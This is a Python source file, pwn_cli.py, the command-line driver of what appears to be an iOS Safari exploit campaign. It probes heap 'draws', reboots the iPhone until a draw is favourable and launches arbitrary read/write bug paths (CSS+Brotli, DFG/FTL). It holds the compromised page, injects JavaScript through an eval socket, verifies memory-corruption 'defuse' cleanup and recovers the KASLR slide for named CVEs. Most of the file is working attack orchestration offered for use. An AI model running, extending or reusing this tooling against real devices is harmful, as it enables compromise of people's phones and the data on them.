# One entry point; every part of the campaign is a subcommand of it.
"""pwn_cli.py -- the ./pwn subcommands (preflight, reroll, go, eval, ...).

`./pwn` without a subcommand is the roll itself (pwn_foreground.py).  The
subcommands are the rest of the Air workflow that used to live in throwaway
shell scripts, folded into one Python CLI so the end user runs ONE
command:

  ./pwn go                  preflight probe -> reboot-until-good (iPhone
                            only) -> full supervised roll -> indefinite hold
  ./pwn preflight           just the fast TZone draw probe (BAD-DRAW exits 6)
  ./pwn reroll              preflight with reboot-until-good as the default
  ./pwn reboot              reboot the iPhone once (never the Mac)
  ./pwn eval '<js>'         one request to the held roll's eval socket
  ./pwn defuse              read/judge the held roll's defuse all-clear
  ./pwn hold | status       local status: pwn pid, boot lock, hold probe,
                            cap beacon, eval socket, recovery/proof telemetry
  ./pwn recover             self-contained recovery state machine: starts
                            its own in-process HTTPS boringfail listener and
                            runs against it (boot gate, verified clean_start ->
                            epoch -> short /r open transaction, same-URL
                            unheld nofake reload + explicit reopen,
                            fail-fast, hold proof marker/state JSON; HOLD_OK
                            keeps serving until interrupted;
                            --dry-run/--verify-only are read-only;
                            --clear-hold removes a valid hold marker (default;
                            --no-clear-hold refuses instead) and continues;
                            --arw cssbrotli|dfg forces the ARW/bug path;
                            --attach-server/W18_BASE_URL keeps external attach
                            mode with no local listener)
  ./pwn holdcheck           read-only post-HOLD proof (script-verified vs
                            eval-verified; fail closed)
  ./pwn kaslr               KASLR slide recovery on the current boot: get a
                            hold, recover the slide, hold the page/slide
                            (tools/overnight_kaslr.py; --overnight = loop;
                            --bug lzfse|lzbitmap selects CVE-2026-132470
                            default or CVE-2026-113910)
  ./pwn deploy-check        Air-safe read-only hash check (source deployment
                            is git push/fetch only; --deploy legacy copy is
                            deprecated; no server restart)

Everything prints a final summary line (and --json where offered); exit
codes: 0 ok, 6 preflight stopped on a bad draw, 1 error/not-all-clear.
Recovery exit codes are documented in RESEARCH.md §3.2.1.
"""
import argparse
import asyncio
import calendar
import hashlib
import json
import os
import re
import shutil
import signal
import socket
import ssl
import stat
import subprocess
import sys
import time
import urllib.parse
import urllib.request

SUBCOMMANDS = ("go", "preflight", "reroll", "reboot", "serve", "eval",
               "defuse", "hold", "status", "recover", "holdcheck",
               "deploy-check", "kaslr")

# Exact recovery exit codes (documented in RESEARCH.md §3.2.1).
EXIT_OK = 0
EXIT_ERROR = 1
EXIT_LISTENER_DOWN = 2
EXIT_BUSY = 3
EXIT_BOOT_GATE_STOP = 6
EXIT_BOOT_MISMATCH = 7
EXIT_HID_FAIL = 8
EXIT_PROOF_FAIL = 10
EXIT_RETRIES_EXHAUSTED = 11
VERDICT_EXIT = {
    "HOLD_OK": EXIT_OK,
    "LISTENER_DOWN": EXIT_LISTENER_DOWN,
    "BUSY": EXIT_BUSY,
    "BOOT_GATE_STOP": EXIT_BOOT_GATE_STOP,
    "BOOT_MISMATCH": EXIT_BOOT_MISMATCH,
    "HID_FAIL": EXIT_HID_FAIL,
    "PROOF_FAIL": EXIT_PROOF_FAIL,
    "BOOT_DEGRADED": EXIT_BOOT_GATE_STOP,
}
HOLD_PROOF_SCHEMA = 1
HOLD_MARKER_NAME = "recovery-HOLD-OK.json"
HOLD_MARKER_TEXT_NAME = "recovery-HOLD-OK.txt"
HOLD_CLEAR_COMMAND = "./pwn recover --clear-hold"
HOLD_CLEAR_HINT = ("clear it explicitly after operator approval with: %s"
                   % HOLD_CLEAR_COMMAND)
RECOVERY_STATE_NAME = "recovery.json"
RECOVERY_PASSES_NAME = "recovery-passes.jsonl"
# A fresh document load after HOLD_OK re-emits one of these; /cont/* keepalive
# beacons are expected after a hold and are deliberately not in this set.
HOLD_LOSS_STAGES = (
    "probe", "build", "s1built", "pool", "pooldone", "setup", "cv",
    "aftrigger", "nofake", "done",
)
RECOVERY_REQUIRED = (
    "gate_install", "gate_selftest", "gate_phasec",
    "pl_restored", "nc_done", "defuse_all_clear", "budget",
    "chain_complete",
)
RECOVERY_EVAL_REQUIRED = (
    "window_sys", "pg_S", "chain_completed", "anchor_conn", "halfboard",
)
RECOVERY_EVAL_EXPR = (
    "(()=>{try{"
    "var t=(document&&document.body&&document.body.innerText)||'';"
    "var pg=window.__pg||null;"
    "var hh=window.__halfHash||null;"
    "return JSON.stringify({"
    "href:location.href,"
    "sys:typeof window.sys,"
    "sysKeys:(window.sys&&typeof window.sys==='object')"
    "?Object.keys(window.sys).length:0,"
    "pgG:pg?pg.g:null,"
    "pgS:(pg&&pg.S!=null)?('0x'+pg.S.toString(16)):null,"
    "anchor:(window.anchor!=null?String(window.anchor):null),"
    "connState:(window.connState!=null?String(window.connState):null),"
    "chainCompleted:(t.indexOf('CHAIN COMPLETED')>=0),"
    "halfReady:!!window.__halfReady,"
    "halfHost:(typeof window.__halfHost),"
    "halfHash:(hh!=null?String(hh):null)"
    "});}catch(e){return JSON.stringify({err:String(e)});}})()"
)


# ------------------------------------------------------------------ shared
def _data_dir(fg, ns):
    return os.path.abspath(ns.data or os.environ.get("W18_DATA")
                           or os.path.join(fg.ROOT, "data"))


def _base(prog, desc):
    """The common flags every subcommand shares (a subset of ./pwn's)."""
    p = argparse.ArgumentParser(prog="pwn " + prog, description=desc)
    p.add_argument("--udid", default=None, help="device UDID (W18_UDID)")
    p.add_argument("--pmd", default=None,
                   help="pymobiledevice3 executable to use (W18_PMD)")
    p.add_argument("--data", default=None, help="data tree (W18_DATA)")
    p.add_argument("--page", default=None, help="page under test (W18_PAGE)")
    p.add_argument("--arw", default=None, metavar="cssbrotli|dfg",
                   help="force the ARW/bug path on /r: cssbrotli (CSS+Brotli) "
                        "or dfg (DFG/FTL); default auto by iOS version "
                        "(W18_ARW)")
    p.add_argument("--port", type=int, default=None, help="HTTPS port (W18_PORT)")
    p.add_argument("--attach-server", "--base-url", dest="attach_server",
                   default=None, metavar="URL",
                   help="explicit external server origin override "
                        "(W18_BASE_URL/W18_ATTACH_SERVER); recover otherwise "
                        "starts its own in-process HTTPS boringfail listener "
                        "and runs against it; explicit override binds/spawns "
                        "no local listener")
    p.add_argument("--verbose", type=int, default=None,
                   help="0 quiet, 1 default, 2 +requests (W18_VERBOSE)")
    p.add_argument("--color", choices=("auto", "always", "never"),
                   default="auto")
    p.add_argument("--utc", action="store_true",
                   help="gutter clock in UTC (files are always UTC)")
    p.add_argument("--log", nargs="?", const="", default=None, metavar="PATH",
                   help="append the stream to PATH (--log with no value = "
                        "the default pwn-<target>.log)")
    p.add_argument("--no-log", action="store_true",
                   help="terminal only: do not append to a log file")
    bf = p.add_mutually_exclusive_group()
    bf.add_argument("--boringfail", dest="boringfail", action="store_true",
                    default=None,
                    help="enable boringfail TLS (default; W18_BORINGFAIL=1)")
    bf.add_argument("--no-boringfail", dest="boringfail", action="store_false",
                    help="disable boringfail and use CA/multi-SAN TLS "
                         "(W18_BORINGFAIL=0)")
    p.add_argument("--boringfail-suffix", default=None,
                   help="wildcard suffix (W18_BORINGFAIL_SUFFIX)")
    p.add_argument("--boringfail-chain", default=None,
                   help="genuine public chain PEM override (default: tracked "
                        "embedded public chain, offline; "
                        "W18_BORINGFAIL_CHAIN)")
    p.add_argument("--boringfail-cache-dir", default=None,
                   help="boringfail cache dir (W18_BORINGFAIL_CACHE_DIR)")
    return p


def _add_gate_opts(p, reroll_default=False):
    import pwn_preflight as pf
    p.add_argument("--automation", dest="automation", action="store_true",
                   default=None,
                   help="Safari automation session ON (W18_AUTOMATION=on; "
                        "off by default so the phone stays interactive)")
    p.add_argument("--no-automation", dest="automation", action="store_false",
                   help="no WebDriver/WebInspector session: HID address-bar "
                        "open (needs DDI), beacon-only watching, probe-less "
                        "hold (W18_AUTOMATION=off; the default).  The preflight "
                        "probe child runs in the same mode")
    p.add_argument("--max", type=int, default=None, metavar="N",
                   help="max probe attempts (default %d)" % pf.DEFAULT_MAX_PROBES)
    p.add_argument("--timeout", type=float, default=None, metavar="SECS",
                   help="wall bound per probe roll (default %.0f)"
                        % pf.DEFAULT_TIMEOUT_S)
    p.add_argument("--reroll", dest="reroll", action="store_true",
                   help="reboot the iPhone between BAD-DRAW probes "
                        "(default for recover/go/reroll)")
    p.add_argument("--no-reroll", dest="reroll", action="store_false",
                   help="never reboot; stop when the draw is bad")
    p.set_defaults(reroll=bool(reroll_default))
    p.add_argument("--reroll-max", type=int, default=None, metavar="N",
                   help="max iPhone reboots (default: --max; 0 = unbounded "
                        "until a confirmed GOOD draw)")
    p.add_argument("--confirm-probes", type=int,
                   default=pf.DEFAULT_CONFIRM_PROBES, metavar="N",
                   help="consecutive GOOD probes required on one boot before "
                        "locking/rolling (default %d; 1 = the old single-probe "
                        "behavior). The post-boot clock sync re-rolls the draw, "
                        "so one GOOD can flip bad"
                        % pf.DEFAULT_CONFIRM_PROBES)
    p.add_argument("--confirm-bad", type=int,
                   default=pf.DEFAULT_CONFIRM_BAD, metavar="N",
                   help="BAD-DRAW probes since the last GOOD required on one "
                        "boot before rerolling/degrading (default %d; a single "
                        "probe D=0 can be a landing miss)"
                        % pf.DEFAULT_CONFIRM_BAD)
    p.add_argument("--settle", type=float, default=pf.GATE_SETTLE_S,
                   metavar="SECS",
                   help="settle gap between confirm probes (default %.0f s)"
                        % pf.GATE_SETTLE_S)
    p.add_argument("--unlock", action="store_true",
                   help="HID swipe-up after a reboot (passcode still by hand)")
    p.add_argument("--fallback", choices=("stop", "roll"), default="stop",
                   help="after --max bad probes: stop (exit 6) or roll anyway")
    p.add_argument("--base-extra", default=None,
                   help="URL levers without probe=1&skippool=1 (default: the "
                        "full canonical set)")
    p.add_argument("--forget-lock", action="store_true",
                   help="drop a stale GOOD-boot lock before probing")
    p.add_argument("--json", action="store_true", help="print JSON at the end")
    return p


def _make_cfg(fg, ns):
    """Build the same Config the roll uses, from the common flags."""
    base = fg.build_parser().parse_args([])
    for k in ("udid", "pmd", "data", "page", "arw", "port", "verbose",
              "color", "utc", "log", "no_log", "automation", "boringfail",
              "boringfail_suffix", "boringfail_chain",
              "boringfail_cache_dir", "attach_server"):
        if hasattr(ns, k):
            setattr(base, k, getattr(ns, k))
    cfg = fg.Config(base)
    if getattr(cfg, "pmd_error", None) and not getattr(cfg, "error", None):
        cfg.error = cfg.pmd_error
    return cfg


def _sink(cfg):
    import pwn_stream as _stream
    return _stream.Sink(level=cfg.verbose, colour=cfg.color, utc=cfg.utc)


def _gate_kwargs(ns):
    import pwn_preflight as pf
    try:
        base_extra = pf.with_arw(ns.base_extra,
                                 getattr(ns, "arw", None)
                                 or os.environ.get("W18_ARW") or "")
    except ValueError:
        base_extra = ns.base_extra
    return dict(
        max_probes=ns.max if ns.max is not None else pf.DEFAULT_MAX_PROBES,
        timeout=(ns.timeout if ns.timeout is not None else pf.DEFAULT_TIMEOUT_S),
        reroll=bool(ns.reroll), reroll_max=ns.reroll_max,
        unlock=bool(ns.unlock), base_extra=base_extra,
        fallback=ns.fallback,
        confirm_probes=(ns.confirm_probes if ns.confirm_probes is not None
                        else pf.DEFAULT_CONFIRM_PROBES),
        confirm_bad=(ns.confirm_bad if getattr(ns, "confirm_bad", None)
                     is not None else pf.DEFAULT_CONFIRM_BAD),
        settle=(ns.settle if ns.settle is not None else pf.GATE_SETTLE_S))


def _run_gate_cli(fg, ns, lock_good=True):
    import asyncio
    import pwn_preflight as pf
    import pwn_reroll as rr
    cfg = _make_cfg(fg, ns)
    sink = _sink(cfg)
    if getattr(cfg, "error", None):
        sink.emit("ERR", cfg.error, 0)
        return 2
    if ns.forget_lock:
        rr.BootLock(rr.lock_path(cfg)).forget()
        sink.emit("BOOT", "boot lock forgotten", 0)
    res = asyncio.run(pf.run_gate(
        cfg, sink, lock_good=lock_good,
        attach_base=getattr(cfg, "attach_server", "") or None,
        **_gate_kwargs(ns)))
    print("PREFLIGHT verdict=%s D=%s boot=%s locked=%s rerolls=%d "
          "confirms=%s"
          % (res["verdict"], res["d"] or "none",
             res["boot"] or "?", res["locked"], res["rerolls"],
             ",".join(res.get("confirms") or []) or "-"))
    if ns.json:
        print(json.dumps(res, sort_keys=True))
    return 6 if res["stop"] else 0


# -------------------------------------------------------------- subcommands
def cmd_preflight(fg, argv):
    import pwn_preflight as pf
    p = _base("preflight", "fast TZone draw probe before the expensive roll "
              "(D=0x0 is BAD-DRAW; nonzero D is GOOD and locks the boot)")
    _add_gate_opts(p, reroll_default=False)
    p.add_argument("--no-lock", action="store_true",
                   help="do not write the GOOD-boot lock on success")
    ns = p.parse_args(argv)
    return _run_gate_cli(fg, ns, lock_good=not ns.no_lock)


def cmd_reroll(fg, argv):
    p = _base("reroll", "reboot the iPhone until a preflight probe is GOOD, "
              "then lock that boot (never the Mac)")
    _add_gate_opts(p, reroll_default=True)
    p.add_argument("--dry-run", action="store_true",
                   help="print the reboot plan and lock state, touch nothing")
    ns = p.parse_args(argv)
    if ns.dry_run:
        import pwn_reroll as rr
        cfg = _make_cfg(fg, ns)
        lock = rr.BootLock(rr.lock_path(cfg))
        print("REROLL dry-run udid=%s cmd=%s"
              % (cfg.udid, " ".join(rr.reboot_plan(cfg))))
        print("lock:", json.dumps(lock.read(), sort_keys=True))
        return 0
    return _run_gate_cli(fg, ns, lock_good=True)


def cmd_serve(fg, argv):
    """Serve-only manual-guided mode: --rolls 0, no device action.

    Prints `MANUAL guide: https://<ip>:<port>/g` (and a terminal QR when
    qrencode exists); the conductor page is guide.html at /g.  This is the
    driverless path from RESEARCH.md §3.2.2: the operator drives
    Safari by hand, the page only reads beacons through the same server.
    """
    p = _base("serve", "serve-only manual-guided mode (runs --rolls 0; no "
              "device is driven; prints the /g guide URL and QR)")
    p.add_argument("--guide", action="store_true",
                   help="print the manual guide URL and QR (the default; "
                        "kept for the documented ./pwn serve --guide form)")
    p.add_argument("--http", action="store_true",
                   help="serve over plain HTTP instead of HTTPS (diagnostic "
                        "only: HTTP uses WebContent.EnhancedSecurity and is "
                        "the wrong draw; the guide refuses http:)")
    p.add_argument("--serve-for", type=float, default=0.0,
                   help="exit by itself after N seconds (0 = wait for SIGINT)")
    ns = p.parse_args(argv)
    child = ["--rolls", "0"]
    if ns.udid:
        child += ["--udid", ns.udid]
    if getattr(ns, "pmd", None):
        child += ["--pmd", ns.pmd]
    if ns.data:
        child += ["--data", ns.data]
    if ns.page:
        child += ["--page", ns.page]
    if getattr(ns, "arw", None):
        child += ["--arw", ns.arw]
    if ns.port is not None:
        child += ["--port", str(ns.port)]
    if ns.verbose is not None:
        child += ["--verbose", str(ns.verbose)]
    if ns.color != "auto":
        child += ["--color", ns.color]
    if ns.utc:
        child += ["--utc"]
    if ns.http:
        child += ["--http"]
    if ns.boringfail is True:
        child += ["--boringfail"]
    elif ns.boringfail is False:
        child += ["--no-boringfail"]
    if ns.boringfail_suffix:
        child += ["--boringfail-suffix", ns.boringfail_suffix]
    if ns.boringfail_chain:
        child += ["--boringfail-chain", ns.boringfail_chain]
    if ns.boringfail_cache_dir:
        child += ["--boringfail-cache-dir", ns.boringfail_cache_dir]
    if ns.serve_for and ns.serve_for > 0:
        child += ["--serve-for", str(ns.serve_for)]
    if ns.no_log:
        child += ["--no-log"]
    elif ns.log is not None:
        child += ["--log"] + ([ns.log] if ns.log else [])
    return fg.main(child)


def cmd_reboot(fg, argv):
    import asyncio
    import pwn_reroll as rr
    p = _base("reboot", "reboot the iPhone once (device only) and wait for "
              "the new BootSessionID; crash store backed up first")
    p.add_argument("--dry-run", action="store_true",
                   help="print the reboot plan and lock state, touch nothing")
    p.add_argument("--unlock", action="store_true",
                   help="HID swipe-up after the reboot")
    p.add_argument("--timeout", type=float, default=None,
                   help="boot-wait timeout seconds (default %.0f)"
                        % rr.BOOT_TIMEOUT_S)
    p.add_argument("--json", action="store_true")
    ns = p.parse_args(argv)
    cfg = _make_cfg(fg, ns)
    sink = _sink(cfg)
    if getattr(cfg, "error", None):
        sink.emit("ERR", cfg.error, 0)
        return 2
    res = asyncio.run(rr.reroll_once(
        cfg, sink, unlock=ns.unlock,
        boot_timeout=(ns.timeout if ns.timeout is not None
                      else rr.BOOT_TIMEOUT_S),
        dry_run=ns.dry_run))
    print(json.dumps(res, sort_keys=True))
    return 0 if res.get("ok") else 1


def cmd_go(fg, argv):
    import asyncio
    import pwn_preflight as pf
    import pwn_reroll as rr
    p = _base("go", "the whole campaign in one command: preflight probe -> "
              "reboot-until-good on BAD-DRAW only (iPhone only) -> full "
              "supervised roll -> indefinite hold.  Default preflight is "
              "--confirm-probes 2 --settle 20; overnight example: ./pwn go "
              "--no-automation --confirm-probes 2 --settle 20")
    _add_gate_opts(p, reroll_default=True)
    p.add_argument("--rolls", type=int, default=1,
                   help="rolls for the full run (default 1; the supervisor "
                        "does its own bounded retries)")
    p.add_argument("--dry-run", action="store_true",
                   help="print the plan (levers, boot lock), touch nothing")
    ns = p.parse_args(argv)
    cfg = _make_cfg(fg, ns)
    sink = _sink(cfg)
    if getattr(cfg, "error", None):
        sink.emit("ERR", cfg.error, 0)
        return 2
    levers = (ns.base_extra if ns.base_extra is not None
              else pf.DEFAULT_BASE_EXTRA)
    import pwn_stream as _stream
    levers = _stream.strip_retry_param(levers)
    levers = pf.with_arw(levers, getattr(ns, "arw", None)
                         or os.environ.get("W18_ARW") or "")
    if ns.dry_run:
        print("GO dry-run udid=%s data=%s automation=%s"
              % (cfg.udid, cfg.data, "on" if cfg.w18_automation else "off"))
        print("probe extra:", pf.probe_extra(levers))
        print("roll extra :", levers)
        print("confirm    : %d probe(s), settle %.0fs"
              % (ns.confirm_probes, ns.settle))
        print("boot lock  :", json.dumps(
            rr.BootLock(rr.lock_path(cfg)).read(), sort_keys=True))
        return 0
    from pwn_backend_air import AirBackend
    if ns.forget_lock:
        rr.BootLock(rr.lock_path(cfg)).forget()
        sink.emit("BOOT", "boot lock forgotten", 0)
    bk = AirBackend(cfg, sink)
    res = asyncio.run(pf.run_gate(
        cfg, sink, lock_good=True, bk=bk,
        attach_base=getattr(cfg, "attach_server", "") or None,
        **_gate_kwargs(ns)))
    print("PREFLIGHT verdict=%s D=%s boot=%s locked=%s rerolls=%d "
          "confirms=%s"
          % (res["verdict"], res["d"] or "none",
             res["boot"] or "?", res["locked"], res["rerolls"],
             ",".join(res.get("confirms") or []) or "-"))
    if ns.json:
        print(json.dumps(res, sort_keys=True))
    if res["stop"]:
        sink.emit("WARN", "GO STOP: no good draw after the probe gate "
                  "(boot=%s)" % (res["boot"] or "?"), 0)
        return 6
    boot = asyncio.run(rr._boot_id(bk)) or res["boot"]
    env = dict(os.environ)
    # The parent gate resolved a port for itself but never bound it: the
    # child must do its own resolution (unasked -> slide), not inherit a
    # stale W18_PORT that Config would treat as pinned.
    if ns.port is None:
        env.pop("W18_PORT", None)
    env["W18_UDID"] = cfg.udid
    if getattr(ns, "pmd", None):
        env["W18_PMD"] = ns.pmd
    env["W18_EXTRA"] = levers
    if cfg.arw:
        env["W18_ARW"] = cfg.arw
    env["W18_AUTOMATION"] = "1" if cfg.w18_automation else "0"
    if getattr(cfg, "attach_server", ""):
        env["W18_BASE_URL"] = cfg.attach_server
    if cfg.w18_automation:
        # The eval socket rides the WebDriver session: with automation off
        # there is no session to drain it, so W18_EVAL is not forced.
        env.setdefault("W18_EVAL", "1")
    if boot:
        env["W18_BOOT_EXPECT"] = boot
    argv_f = [os.path.join(cfg.root, "pwn"), "--rolls", str(int(ns.rolls)),
              "--udid", cfg.udid]
    if not cfg.w18_automation:
        argv_f += ["--no-automation"]
    if getattr(cfg, "attach_server", ""):
        argv_f += ["--attach-server", cfg.attach_server]
    if ns.data:
        argv_f += ["--data", cfg.data]
    if ns.page:
        argv_f += ["--page", ns.page]
    if getattr(ns, "arw", None):
        argv_f += ["--arw", ns.arw]
    if ns.port is not None:
        argv_f += ["--port", str(ns.port)]
    if ns.verbose is not None:
        argv_f += ["--verbose", str(ns.verbose)]
    if ns.color != "auto":
        argv_f += ["--color", ns.color]
    if ns.no_log:
        argv_f += ["--no-log"]
    elif ns.log is not None:
        argv_f += ["--log"] + ([ns.log] if ns.log else [])
    if ns.utc:
        argv_f += ["--utc"]
    sink.emit("BOOT", "GO FULL boot=%s cmd=%s"
              % (boot or "?", " ".join(argv_f)), 0)
    p = subprocess.Popen(argv_f, env=env)
    try:
        return p.wait()
    except KeyboardInterrupt:
        try:
            p.send_signal(2)
        except Exception:
            pass
        try:
            return p.wait(timeout=20)
        except Exception:
            return 130


# -------------------------------------------------------------------- eval
def _ts_epoch(stamp):
    if not stamp:
        return None
    try:
        return calendar.timegm(time.strptime(str(stamp)[:19],
                                             "%Y-%m-%dT%H:%M:%S"))
    except Exception:
        return None


def find_eval_sock(data_dir):
    """Newest <data>/runs/*/eval/ctl.sock (the held roll's eval socket)."""
    runs = os.path.join(data_dir, "runs")
    cands = []
    try:
        for name in os.listdir(runs):
            p = os.path.join(runs, name, "eval", "ctl.sock")
            if os.path.exists(p):
                try:
                    cands.append((os.stat(p).st_mtime, p))
                except OSError:
                    pass
    except OSError:
        return None
    if not cands:
        return None
    cands.sort()
    return cands[-1][1]


def eval_one(sock, js, timeout=10.0, req_id=0):
    """One request per connection (arroll.eval_serve); returns the reply dict."""
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.settimeout(float(timeout) + 5.0)
    try:
        s.connect(sock)
        s.sendall((json.dumps({"id": req_id, "js": js,
                               "timeout": float(timeout)}) + "\n").encode())
        buf = b""
        while not buf.endswith(b"\n"):
            c = s.recv(65536)
            if not c:
                break
            buf += c
    finally:
        s.close()
    line = buf.decode("utf-8", "replace").strip()
    try:
        return json.loads(line)
    except ValueError:
        return {"id": req_id, "ok": 0, "err": "bad reply", "raw": line}


def cmd_eval(fg, argv):
    p = argparse.ArgumentParser(
        prog="pwn eval",
        description="send JS to a held roll's eval socket (one request per "
                    "connection; the js string is a function body: `return`)")
    p.add_argument("--sock", default=None,
                   help="ctl.sock path (default: newest under --data)")
    p.add_argument("--data", default=None, help="data tree (W18_DATA)")
    p.add_argument("--timeout", type=float, default=10.0)
    p.add_argument("--id", type=int, default=None)
    p.add_argument("js", nargs="?",
                   help="function body; omit to read snippets from stdin")
    ns = p.parse_args(argv)
    data = _data_dir(fg, ns)
    sock = (ns.sock or os.environ.get("EVAL_SOCK")
            or find_eval_sock(data))
    if not sock or not os.path.exists(sock):
        sys.stderr.write("pwn eval: no eval socket (use --sock or EVAL_SOCK; "
                         "a held roll started with W18_EVAL=1 creates "
                         "<data>/runs/<pass>/eval/ctl.sock)\n")
        return 1
    if ns.js is not None:
        snippets = [ns.js]
    else:
        snippets = [ln for ln in sys.stdin.read().splitlines() if ln.strip()]
    rc = 0
    for i, js in enumerate(snippets):
        rid = (ns.id if ns.id is not None else 0) + i
        rep = eval_one(sock, js, ns.timeout, rid)
        print(json.dumps(rep, sort_keys=True))
        if isinstance(rep, dict) and not rep.get("ok"):
            rc = 1
    return rc


# ------------------------------------------------------------------ defuse
def last_defuse_line(beacons_path):
    """Decoded line of the last /defuse beacon, or None."""
    import pwn_preflight as pf
    last = None
    try:
        with open(beacons_path, "r", encoding="utf-8", errors="replace") as fh:
            for ln in fh:
                ev = pf.parse_beacon_line(ln)
                if ev and ev.get("stage") == "defuse":
                    last = urllib.parse.unquote(ln)
    except OSError:
        return None
    return last


def _defuse_fields(obj):
    """Flatten one decoded /defuse object into the fields judge_defuse reads.

    The page emits two shapes: the flat record (older page) and a wrapper
    whose report is nested under "d":

      {"ph": "restored", "d": {ds, rt, cleared, ...}, "qn": .., "docs": ..}
          -- the /pl/restored task's post-rows defuse
      {"census": .., "d": {ds, ..}, "docs": [..], "n": .., "patched": ..}
          -- the /rep2 defuse

    The nested record wins over the wrapper's scalars; the wrapper's
    top-level census is kept when the nested one is absent (it is repeated
    up there on purpose so the 1600-char cap cannot truncate it away).
    """
    fields = {k: v for k, v in obj.items() if k != "d"}
    nested = obj.get("d")
    if isinstance(nested, dict):
        fields.update(nested)
        # the wrapper's census is the deliberate top-level repeat: keep it
        # when the nested record lost it (truncation) or has a null one
        top = obj.get("census")
        if ("census" in obj and fields.get("census") in (None, "")
                and top not in (None, "")):
            fields["census"] = top
    elif "d" in obj:
        fields["d"] = nested
    return fields


def _nested_object(text, key="d"):
    """The complete JSON object after `"key":` in a possibly-truncated row.

    The page caps a beacon payload at 1600 chars, so the wrapper can lose
    its tail while the nested report is already complete -- raw_decode on
    the whole row fails, but the nested object still parses.
    """
    m = re.search(r'"%s"\s*:\s*' % re.escape(key), text)
    if not m:
        return None
    try:
        obj, _end = json.JSONDecoder().raw_decode(text[m.end():])
    except ValueError:
        return None
    return obj if isinstance(obj, dict) else None


def parse_defuse(decoded):
    """(fields dict, truncated bool, raw payload) from one decoded beacon.

    Accepts both payload shapes (flat and nested under "d", see
    _defuse_fields) and both row forms (/pl/restored's ph:"restored" and the
    /rep2 census wrapper).  A truncated payload keeps the fields that did
    arrive: the regex scan plus a fully-parsed nested "d" record.
    """
    i = decoded.rfind("defuse?")
    if i < 0:
        return None, False, ""
    rest = decoded[i + 7:].strip()
    j = rest.find(" HTTP/")
    if j >= 0:
        rest = rest[:j]
    rest = rest.strip()
    try:
        obj, _end = json.JSONDecoder().raw_decode(rest)
    except ValueError:
        obj = None
    if isinstance(obj, dict):
        return _defuse_fields(obj), False, rest
    fields = {}
    for m in re.finditer(r'"([A-Za-z0-9_]+)":\s*("?)([^",}]*)\2', rest):
        fields[m.group(1)] = m.group(3)
    nested = _nested_object(rest)
    if nested is not None:
        fields.update(nested)       # a whole nested record beats the regex
    if "census" in rest and "census" not in fields:
        fields["census"] = "present"
    return fields, True, rest


def judge_defuse(fields, truncated=False):
    """The all-clear verdict: ds, rt:c, cleared>=3, rbf 0, r28/map 0x0.

    `census` is informational: on a boot where the keeper already zeroed the
    map there is nothing fresh to census and the field is legitimately null
    (the Air g1797605976a report), so it does not fail the verdict.
    """
    def g(k):
        return fields.get(k)
    cleared = g("cleared")
    cleared_s = "" if cleared is None else str(cleared)
    checks = {
        "ds": g("ds") not in (None, "", "null"),
        "rt=c": g("rt") == "c",
        "cleared>=3": cleared_s.isdigit() and int(cleared_s) >= 3,
        "rbf=0": g("rbf") in (None, "0", 0),
        "r28after=0x0": g("r28after") in ("0x0", "0"),
        "mapafter=0x0": g("mapafter") in ("0x0", "0"),
    }
    census = g("census")
    if census is None:
        census_state = "truncated" if truncated else "null"
    elif census in ("null", ""):
        census_state = "null"
    else:
        census_state = "present"
    return {"checks": checks, "all_clear": all(checks.values()),
            "truncated": bool(truncated), "census": census_state}


def cmd_defuse(fg, argv):
    p = _base("defuse", "read the held roll's defuse all-clear from the "
              "beacon log (ds non-null, rt:'c', cleared>=3, rbf:0, "
              "r28after/mapafter 0x0)")
    p.add_argument("--file", default=None, help="beacons.log override")
    p.add_argument("--json", action="store_true")
    ns = p.parse_args(argv)
    path = ns.file or os.path.join(_data_dir(fg, ns), "beacons.log")
    line = last_defuse_line(path)
    if line is None:
        print("DEFUSE none in %s" % path)
        return 1
    fields, truncated, raw = parse_defuse(line)
    if fields is None:
        print("DEFUSE unparseable row")
        return 1
    verdict = judge_defuse(fields, truncated)
    shown = {k: fields.get(k) for k in
             ("ds", "rt", "cleared", "rbf", "r28after", "mapafter",
              "census", "why", "armed", "healed")}
    print("raw:", raw[:1200])
    print("fields:", shown)
    print("checks:", verdict["checks"])
    print("census:", verdict["census"])
    if truncated:
        print("NOTE: payload truncated -- the live eval socket is the "
              "authoritative read: ./pwn eval 'return window.sys.repair()'")
    print("ALL-CLEAR" if verdict["all_clear"] else "NOT-ALL-CLEAR")
    if ns.json:
        print(json.dumps({"verdict": verdict, "fields": fields},
                         sort_keys=True))
    return 0 if verdict["all_clear"] else 1


# --------------------------------------------------------------- status
def _drv_rows(beacons_path):
    """Yield (name, payload_text) for /drv/* rows in beacons.log."""
    try:
        fh = open(beacons_path, "r", encoding="utf-8", errors="replace")
    except OSError:
        return
    with fh:
        for ln in fh:
            s = urllib.parse.unquote(ln)
            i = s.find("/beacon/")
            if i < 0:
                continue
            rest = s[i + 8:]
            target, sep, payload = rest.partition("?")
            target = target.split(" ", 1)[0]
            if target.startswith("drv/"):
                tail = target[4:]
            elif "/drv/" in target:
                tail = target.split("/drv/", 1)[1]
            else:
                continue
            name = tail.split("/", 1)[0]
            payload = payload.strip() if sep else ""
            h = payload.find(" HTTP/")
            if h >= 0:
                payload = payload[:h]
            yield name, payload


def hold_from_runlog(run_dir):
    """The hold as run.log tells it, when no drv/holdprobe row exists."""
    path = os.path.join(run_dir, "run.log")
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as fh:
            text = fh.read()
    except OSError:
        return None
    i = text.rfind("GATES -> HOLDING")
    if i < 0:
        return None
    tail = text[i:]
    if "HOLD-END" in tail:
        return None
    last = None
    for ln in tail.splitlines():
        if "HOLD-NOPROBE" in ln:
            last = ln.strip()
    return {"run": os.path.basename(run_dir.rstrip(os.sep)),
            "payload": last or "no-probe (holding)"}


def status_report(data_dir):
    """Local-only status: pwn pid, boot lock, hold probe, cap, eval socket."""
    import pwn_reroll as rr
    rep = {"data": data_dir, "pwn_pid": None, "pwn_alive": False,
           "lock": None, "hold": None, "cap": None, "eval_sock": None,
           "hold_noprobe": None, "newest_run": None, "page": None,
           "gates": None}
    pidf = os.path.join(data_dir, "state", "pwn.pid")
    try:
        pid = int(open(pidf, "r", encoding="utf-8").read().strip())
        rep["pwn_pid"] = pid
        try:
            os.kill(pid, 0)
            rep["pwn_alive"] = True
        except OSError:
            rep["pwn_alive"] = False
    except (OSError, ValueError):
        pass
    cfg_stub = type("C", (), {"state": os.path.join(data_dir, "state")})
    try:
        rep["lock"] = rr.BootLock(rr.lock_path(cfg_stub)).read() or None
    except Exception:
        pass
    beacons = os.path.join(data_dir, "beacons.log")
